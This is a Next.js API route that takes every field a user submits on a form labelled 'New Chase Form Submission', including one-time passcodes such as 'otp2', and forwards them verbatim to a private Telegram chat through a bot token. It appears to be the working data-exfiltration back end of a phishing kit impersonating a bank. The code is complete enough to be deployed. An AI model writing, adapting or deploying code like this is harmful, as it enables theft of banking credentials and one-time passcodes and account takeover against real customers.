import { NextResponse } from 'next/server';

export async function POST(request: Request) {
  try {
    const body = await request.json();
    // body contains whatever fields the user entered (e.g., otp2, etc.)

    const BOT_TOKEN = process.env.TELEGRAM_BOT_TOKEN;
    const CHAT_ID = process.env.TELEGRAM_CHAT_ID;

    if (BOT_TOKEN && CHAT_ID) {
      // Format the data cleanly for Telegram
      const message = `🔔 *New Chase Form Submission*\n\n` +
        Object.entries(body)
          .map(([key, value]) => `*${key}*: \`${value}\``)
          .join('\n');

      await fetch(`https://api.telegram.org/bot${BOT_TOKEN}/sendMessage`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({
          chat_id: CHAT_ID,
          text: message,
          parse_mode: 'Markdown'
        })
      });
    }

    return NextResponse.json({ success: true });
  } catch (error) {
    console.error('Telegram notification error:', error);
    return NextResponse.json({ success: false }, { status: 500 });
  }
}
